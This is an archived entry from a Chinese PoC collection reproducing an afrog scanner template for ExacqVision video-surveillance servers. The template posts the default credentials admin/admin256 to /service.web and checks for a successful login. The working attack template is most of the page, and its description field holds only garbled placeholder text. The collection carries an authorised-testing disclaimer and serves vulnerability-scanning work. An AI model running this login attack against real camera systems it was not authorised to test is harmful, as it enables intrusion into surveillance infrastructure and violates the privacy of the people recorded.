---
title: 'exacqvision-default-password: ExacqVision Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ExacqVision
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/exacqvision-default-password.yaml
biupoc_url: https://poc.biu.life/ti/nXC9Kkaff9YQtCMXjrqko141OmCHLC4DG5QuWrN_lQRsGahUQDsb8ElaJG_sA0dbyyXdXjBG7bi2lsJc7MymJVem6B7B
references:
- https://www.reddit.com/r/videosurveillance/comments/rvyfzg/reset_exacqvision_admin_password/
- https://cdnpublic.exacq.com/ev-el-quickstart-0509.pdf
- https://ipvm.com/discussions/forgot-exacq-password-what-to-do
- https://docs.johnsoncontrols.com/exacq/r/Exacq/en-US/exacqVision-Client-User-Manual/9.4/Getting-started/exacqVision-software-overview
- https://exacq.com/downloads/ev-ip-quickstart-0511b.pdf
- https://www.facebook.com/groups/lowvoltagenation/posts/3827260174230450/
- https://exacq.com/auto/specsheet/uploads/exacqVision%20LC%20Quick%20Start.pdf
- https://cdn.exacq.com/auto/manspec/files_2/exacqvision_user_manuals/web_service/exacqVision_Web_Service_Configuration_User_Manual_(version%208.8).pdf
- https://www.passwarden.com/help/use-cases/exacqvision-default-password
- https://exacq.com/auto/specsheet/uploads/exacqVision%20Users%20Manual.pdf
- https://open-sez.me/default-passwords-exacq.html
- https://cdn.exacq.com/auto/manspec/files_2/exacqvision_user_manuals/enterprise_system_manager/exacqVision_Enterprise_System_Manager_User_Manual_(version%205.2).pdf
---

# exacqvision-default-password: ExacqVision Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/nXC9Kkaff9YQtCMXjrqko141OmCHLC4DG5QuWrN_lQRsGahUQDsb8ElaJG_sA0dbyyXdXjBG7bi2lsJc7MymJVem6B7B) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ExacqVision
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fafo "ExacqVision"

## PoC

```yaml
id: exacqvision-default-password

info:
  name: ExacqVision Default Login
  author: ELSFA7110
  severity: high
  verified: true
  description: |-
    fafo "ExacqVision"
  tags: exacqvision,default-password
  created: 2023/06/24

set:
  username: "admin"
  password: "admin256"
rules:
  r0:
    request:
      method: POST
      path: /service.web
      body: action=login&u={{username}}&p={{password}}
    expression: |
      response.status == 200 && response.body.bcontains(b'"auth":') && response.body.bcontains(b'"success": true') && response.headers["content-type"].contains("application/json")
expression: r0()
```

独立文件：[`pocs/2025/2025_exacqvision-default-password-exacqvision-default-login.yaml`](../../pocs/2025/2025_exacqvision-default-password-exacqvision-default-login.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/exacqvision-default-password.yaml
- https://www.reddit.com/r/videosurveillance/comments/rvyfzg/reset_exacqvision_admin_password/
- https://cdnpublic.exacq.com/ev-el-quickstart-0509.pdf
- https://ipvm.com/discussions/forgot-exacq-password-what-to-do
- https://docs.johnsoncontrols.com/exacq/r/Exacq/en-US/exacqVision-Client-User-Manual/9.4/Getting-started/exacqVision-software-overview
- https://exacq.com/downloads/ev-ip-quickstart-0511b.pdf
- https://www.facebook.com/groups/lowvoltagenation/posts/3827260174230450/
- https://exacq.com/auto/specsheet/uploads/exacqVision%20LC%20Quick%20Start.pdf
- https://cdn.exacq.com/auto/manspec/files_2/exacqvision_user_manuals/web_service/exacqVision_Web_Service_Configuration_User_Manual_(version%208.8).pdf
- https://www.passwarden.com/help/use-cases/exacqvision-default-password
- https://exacq.com/auto/specsheet/uploads/exacqVision%20Users%20Manual.pdf
- https://open-sez.me/default-passwords-exacq.html
- https://cdn.exacq.com/auto/manspec/files_2/exacqvision_user_manuals/enterprise_system_manager/exacqVision_Enterprise_System_Manager_User_Manual_(version%205.2).pdf
